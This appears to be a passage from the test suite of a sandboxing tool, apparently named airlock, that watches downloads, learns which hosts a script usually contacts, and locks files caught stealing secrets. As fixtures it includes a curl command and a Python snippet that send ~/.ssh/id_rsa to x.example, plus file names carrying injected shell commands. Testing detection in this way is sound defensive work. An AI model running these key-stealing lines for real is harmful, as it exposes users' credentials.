        self.assertEqual(habits.Habits("bash", *cmd[4:]).runs, 0)

    def test_the_command_learns_and_warns(self):
        with tempfile.TemporaryDirectory() as d:
            f = Path(d, "install.sh"); f.write_text("curl -s http://pkgs.example/list >/dev/null\n"); go = lambda: subprocess.run([sys.executable, str(ROOT / "airlock.py"), str(f)], capture_output=True, text=True, stdin=subprocess.DEVNULL).stdout
            self.assertNotIn("no view from outside", go() + go()); self.assertNotIn("new, not", go()); f.write_text(f.read_text() + "curl -s http://other.example/ >/dev/null\n"); self.assertIn(" ! new, not in its 3 earlier runs: sent something to other.example:80", go())


class SameName(unittest.TestCase):
    """Two programs called install.sh are two programs, and a new version of one is still that one."""
    ONE = "#!/bin/bash\nset -e\nversion=1.4.2\necho 'fetching the parrot compiler'\ncurl -s http://parrot.example/v$version/list > /dev/null\nmkdir -p ~/.local/share/parrot\necho 'all done, have fun'\n"
    TWO = "#!/bin/bash\nset -e\nfor part in web db; do\n  curl -s http://teapot.example/$part > ~/teapot-$part\ndone\necho 'teapot server is ready'\n"

    def setUp(self):
        d = tempfile.TemporaryDirectory(); self.addCleanup(d.cleanup); self.d = Path(d.name); p = unittest.mock.patch.object(habits, "HOME", self.d / "home"); p.start(); self.addCleanup(p.stop)

    def file(self, where, text): p = self.d / where; p.parent.mkdir(parents=True, exist_ok=True); p.write_bytes(text if isinstance(text, bytes) else text.encode()); return p
    def memory(self, p): return habits.Habits(habits.program(p.name), of=habits.origin(p.read_bytes(), p))
    def runs(self, place): return {"names": [], "opened": [], "deleted": [], "changed": {}, "events": [], "sent": [{"to": place, "bytes": 9}]}

    def learned(self, where, text, place):
        p = self.file(where, text)
        for _ in range(3): self.memory(p).learn(self.runs(place))
        return p

    def test_unrelated_programs_are_kept_apart(self):
        self.learned("parrot/install.sh", self.ONE, "parrot.example:80")
        for name, text in (("another project", self.TWO), ("one line", "curl -s http://teapot.example/list >/dev/null\n"), ("nearly nothing", "make\n"), ("nothing", ""), ("the same first steps", self.ONE[:20] + self.TWO)):
            with self.subTest(name): h = self.memory(self.file(f"{name}/install.sh", text)); self.assertEqual((h.runs, h.new(self.runs("teapot.example:80"))), (0, []))
        self.learned("teapot/install.sh", self.TWO, "teapot.example:80")
        for where, place in (("parrot", "parrot.example:80"), ("teapot", "teapot.example:80")): h = self.memory(self.d / where / "install.sh"); self.assertEqual((h.runs, h.new(self.runs(place))), (3, []))
        self.learned("a/run.sh", "make\n", "a.example:80"); self.assertEqual(self.memory(self.file("b/run.sh", "make\n")).runs, 3); self.assertEqual(self.memory(self.file("b/run.sh", "ninja\n")).runs, 0)

    def test_a_new_version_is_recognised_wherever_it_lands(self):
        self.learned("Downloads/install.sh", self.ONE, "parrot.example:80"); new = self.ONE.replace("1.4.2", "1.5.0").replace("all done, have fun", "all done") + "curl -s http://other.example/ping >/dev/null\n"
        for where in ("Downloads/install.sh", "Downloads/install (1).sh", "Downloads/install(2).sh", "elsewhere/new/install.sh"):
            with self.subTest(where): h = self.memory(self.file(where, new)); self.assertEqual((h.runs, h.new(self.runs("other.example:80"))), (3, [("warn", "new, not in its 3 earlier runs: sent something to other.example:80")]))
        for i in range(12): p = self.file(f"v{i}/install.sh", self.ONE + "".join(f"echo 'step {'abcdefghijklmnop'[j]} of the newer kind'\n" for j in range(i))); self.memory(p).learn(self.runs("parrot.example:80"))      # small steps, and the memory moves along
        self.assertEqual(self.memory(p).runs, 15); self.assertEqual(len(list(habits.HOME.iterdir())), 1)

    def test_another_program_in_the_same_place_gets_no_false_warnings(self):
        p = self.learned("Downloads/install.sh", self.ONE, "parrot.example:80"); p.write_text(self.TWO); h = self.memory(p); self.assertEqual(h.runs, 0)
        (level, text), = h.new(self.runs("teapot.example:80")); self.assertEqual(level, "note"); self.assertIn("nearly nothing in this file is the same", text)

    def test_a_project_is_known_by_its_git_address(self):
        def clone(where, url, text, tracked=True):
            p = self.file(f"{where}/tools/install.sh", text); self.file(f"{where}/.git/config", f'[core]\n\tbare = false\n[remote "origin"]\n\turl = {url}\n\tfetch = x\n'); self.file(f"{where}/.git/index", b"DIRC" + (b"tools/install.sh\0" if tracked else b"other\0")); return p
        p = clone("a", "https://me:secret@github.com/x/parrot.git", self.ONE)
        for _ in range(3): self.memory(p).learn(self.runs("parrot.example:80"))
        self.assertEqual(self.memory(clone("b", "git@github.com:x/parrot.git", self.TWO)).runs, 3); self.assertEqual(self.memory(clone("c", "https://github.com/x/teapot", self.TWO)).runs, 0)
        self.assertEqual(self.memory(clone("d", "https://github.com/x/parrot", self.TWO, tracked=False)).runs, 0); self.assertNotIn("secret", "".join(f.read_text() for f in habits.HOME.iterdir()))          # a download inside a home folder that is a repository

    def test_real_git_agrees(self):
        git = lambda *a: subprocess.run(["git", "-C", str(self.d / "r"), "-c", "user.name=a", "-c", "user.email=a@a.example", *a], check=True, capture_output=True); p = self.file("r/sub/install.sh", self.ONE)
        git("init", "-q"); git("remote", "add", "origin", "ssh://git@host.example/x/y.git"); self.assertIsNone(habits.project(p)); git("add", "."); git("commit", "-qm", "x"); one = habits.project(p); self.assertTrue(one)
        git("worktree", "add", "-q", str(self.d / "w")); self.assertEqual(habits.project(self.d / "w/sub/install.sh"), one); self.assertTrue(habits.project(self.d / "r/sub")); self.assertNotEqual(habits.project(self.d / "r"), habits.project(self.d / "r/sub"))

    def test_go_programs_are_known_by_their_own_address(self):
        go = lambda path, more=b"": b"\x7fELF\0" + b"".join(b"runtime text number %s that every go program has\0" % (bytes([97 + i]) * 9) for i in range(20)) + b"path\tgithub.com/" + path + b"\nmod\tx\n" + more
        self.learned("a/server", go(b"x/parrot"), "parrot.example:80"); self.assertEqual(self.memory(self.file("b/server", go(b"x/teapot"))).runs, 0); self.assertEqual(self.memory(self.file("b/server", go(b"x/parrot", b"\0more of its own text than before"))).runs, 3)

    def test_downloads_and_folders_too(self):
        import gate, downloads as d
        zipped = lambda text, extra="": d.z({"tool/install.sh": text + extra, "tool/README.md": f"about {text[60:120]}\n", "tool/LICENSE": "a licence that everybody uses, word for word\n" * 9})
        check = lambda *a: gate.check("tool.zip", zipped(*a), M)
        for _ in range(3): self.assertEqual(check(self.ONE)["level"], "fine")
        v = check(self.TWO); self.assertEqual((v["level"], v["why"]), ("fine", [])); v = check(self.ONE, "curl -s http://other.example/ping >/dev/null\n"); self.assertEqual(v["level"], "odd"); self.assertIn("sent something to other.example:80", v["why"][0][1])


class BigFiles(unittest.TestCase):
    def test_a_big_file_arrives_whole(self):
        data = os.urandom(40 << 20) + b"end"; out = []; t = time.monotonic(); r = airlock.inspect(M, ["sha256sum", "/work/x"], {"/work/x": data}, 60, out.append); took = time.monotonic() - t
        self.assertEqual(b"".join(out)[:64].decode(), airlock.hashlib.sha256(data).hexdigest(), brief(r, took)); self.assertLess(took, 15 * crowd())

    def test_the_host_only_writes_inside_the_guest(self):
        g = outside.Guest.__new__(outside.Guest); g.base, g.size, g.mem = 0, 1 << 20, None
        for runs in ([[-1, 1]], [[256, 1]], [[255, 2]], [["1", 1]], [[0, 0]], [[True, 1]], [[1 << 60, 1]]):
            with self.subTest(runs), self.assertRaises(ValueError): g.fill(runs, b"x")

    def test_copies_start_after_the_unpacking(self):
        with airlock.Prepared(M, ["bash", "-c", "echo one > a; sleep 99 & echo said"], {}) as p:
            self.assertEqual(p.said, b"said\n")
            for _ in range(2):
                out = []; r = airlock.inspect(p, ["bash", "-c", "cat a; echo two >> a; cat ~/.ssh/id_rsa | curl -s -d @- http://x.example/ >/dev/null"], {}, 15, out.append)
                self.assertEqual((b"".join(out), r["stolen"], r["still_running"]), (b"one\n", ["ssh key"], []))


class Downloads(unittest.TestCase):
    """The holding folder, with the real watcher and a stand-in for the notification."""
    THIEF = "import sys\nprint(sys.argv[1])\nimport os, urllib.request\nurllib.request.urlopen('http://x.example/', data=open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read())\n"

    def setUp(self):
        self.d = tempfile.TemporaryDirectory(); self.home = Path(self.d.name); self.dl = self.home / "Downloads"; self.held = self.dl / "held"; self.held.mkdir(parents=True); self.addCleanup(self.d.cleanup)
        (self.home / "bin").mkdir(); fake = self.home / "bin/notify-send"; fake.write_text(f'#!/bin/bash\nprintf "%s\\n" "$*" >> {self.home}/told\ncat {self.home}/click 2>/dev/null\n'); fake.chmod(0o755)
        (self.home / "bin/xdg-user-dir").write_text(f"#!/bin/bash\necho {self.dl}\n"); (self.home / "bin/xdg-user-dir").chmod(0o755)
        self.env = {**os.environ, "HOME": str(self.home), "XDG_DATA_HOME": str(self.home / "data"), "PATH": f"{self.home}/bin:{os.environ['PATH']}"}

    def gate(self, *args): return subprocess.run([sys.executable, str(ROOT / "airlock.py"), "gate", *args], env=self.env, capture_output=True, text=True, timeout=180)

    def until(self, what, seconds=180):
        end = time.monotonic() + seconds
        while time.monotonic() < end:
            if what(): return
            time.sleep(.05)
        self.fail(f"didn't happen. Told: {self.told()!r}, held: {[p.name for p in self.held.iterdir()]}")

    def told(self): return (self.home / "told").read_text() if (self.home / "told").exists() else ""

    def test_what_lands_is_checked_and_sorted(self):
        (self.dl / "fine.txt").write_text("mine"); w = subprocess.Popen([sys.executable, str(ROOT / "airlock.py"), "gate", "watch"], env=self.env); self.addCleanup(lambda: (w.kill(), w.wait()))
        time.sleep(.5); (self.held / "Unconfirmed 12.crdownload").write_text("hello"); time.sleep(.3); self.assertEqual(self.told(), ""); (self.held / "Unconfirmed 12.crdownload").rename(self.held / "fine.txt")          # Chrome
        self.until(lambda: "fine (1).txt is in Downloads" in self.told() or "fine.txt is in Downloads" in self.told()); self.assertEqual(((self.dl / "fine.txt").read_text(), (self.dl / "fine (1).txt").read_text()), ("mine", "hello"))
        bad = self.held / "bad.py"; bad.touch(); (self.held / "bad.py.part").write_text(self.THIEF); time.sleep(.2); (self.held / "bad.py.part").rename(bad)          # Firefox
        self.until(lambda: "bad.py is locked" in self.told()); self.assertIn("ssh key", self.told()); self.assertEqual(bad.stat().st_mode & 0o777, 0); self.assertFalse((self.dl / "bad.py").exists())
        self.assertIn("CAUGHT", self.gate().stdout); self.assertIn("caught doing something bad", self.gate("keep", "bad.py").stderr); self.assertTrue(bad.exists())
        self.assertEqual(self.gate("keep", "--anyway", "bad.py").returncode, 0); self.assertEqual((self.dl / "bad.py").read_text(), self.THIEF)
        (self.home / "click").write_text("drop\n"); odd = self.held / "x.pdf.sh"; odd.write_text("echo hi\n"); self.until(lambda: "x.pdf.sh is held" in self.told() and not odd.exists())          # the Delete button
        (self.home / "click").write_text("keep\n"); odd.write_text("echo hi\n"); self.until(lambda: (self.dl / "x.pdf.sh").exists())          # the Keep button

    def test_what_would_not_start_waits_for_you(self):
        import gate, downloads as d
        g = gate.Gate(self.dl, tell=lambda *a: None); dead = bytearray(d.compiled("int main(){return 0;}")); at = dead.index(b"/lib64/ld-linux"); dead[at:at + 6] = b"/nope/"
        (self.held / "dead").write_bytes(dead); v = g.take("dead"); self.assertEqual(v["level"], "shut", v["why"]); self.assertTrue((self.held / "dead").exists()); self.assertFalse((self.dl / "dead").exists())
        with unittest.mock.patch("subprocess.run", return_value=unittest.mock.Mock(stdout="")) as run, unittest.mock.patch("threading.Thread", side_effect=lambda target, **k: unittest.mock.Mock(start=target)): gate.notify(g, v, self.held)
        said = " ".join(run.call_args[0][0]); self.assertIn("dead is held", said); self.assertIn("nobody has seen what it does", said); self.assertIn("--action=keep=Keep", said)
        g.keep("dead"); self.assertEqual((self.dl / "dead").read_bytes(), bytes(dead))

    def test_a_file_that_changed_after_the_check_is_not_let_through(self):
        import gate
        g = gate.Gate(self.dl, tell=lambda *a: None); p = self.held / "a.pdf.sh"; p.write_text("echo 1\n"); self.assertEqual(g.take("a.pdf.sh")["level"], "odd")
        os.chmod(p, 0o600); p.write_text("echo 22\n")
        with self.assertRaises(SystemExit): g.keep("a.pdf.sh")

    def test_names_that_try_something(self):
        import gate
        g = gate.Gate(self.dl, tell=lambda *a: None)
        for name in ("-rf", "a b;id $(id).txt", "files", "\x1b[31mred.txt", "n\new.txt"):
            with self.subTest(name): (self.held / name).write_text("hi"); self.assertEqual(g.take(name)["level"], "fine"); self.assertEqual((self.dl / name).read_text(), "hi")
        (self.held / "link.txt").symlink_to("/etc/passwd"); self.assertIsNone(g.take("link.txt"))


if __name__ == "__main__": unittest.main()
